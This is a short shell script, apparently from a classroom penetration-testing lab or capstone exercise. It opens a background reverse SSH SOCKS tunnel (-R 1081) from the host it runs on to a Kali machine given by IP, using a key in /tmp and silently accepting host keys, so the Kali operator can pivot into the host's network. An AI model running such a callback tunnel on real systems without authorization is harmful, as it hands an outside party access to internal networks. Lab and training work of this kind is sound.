#!/bin/sh
set -eu

if [ "$#" -ne 1 ]; then
  printf 'Uso: %s <IP_DA_KALI_NA_VPN_DA_SALA>\n' "$0" >&2
  exit 2
fi

callback_ip=$1
ssh -fN -i /tmp/capstone-vpn-pivot \
  -o StrictHostKeyChecking=accept-new \
  -o UserKnownHostsFile=/tmp/capstone-vpn-known-hosts \
  -o BatchMode=yes \
  -o ExitOnForwardFailure=yes \
  -R 1081 "kali@$callback_ip"
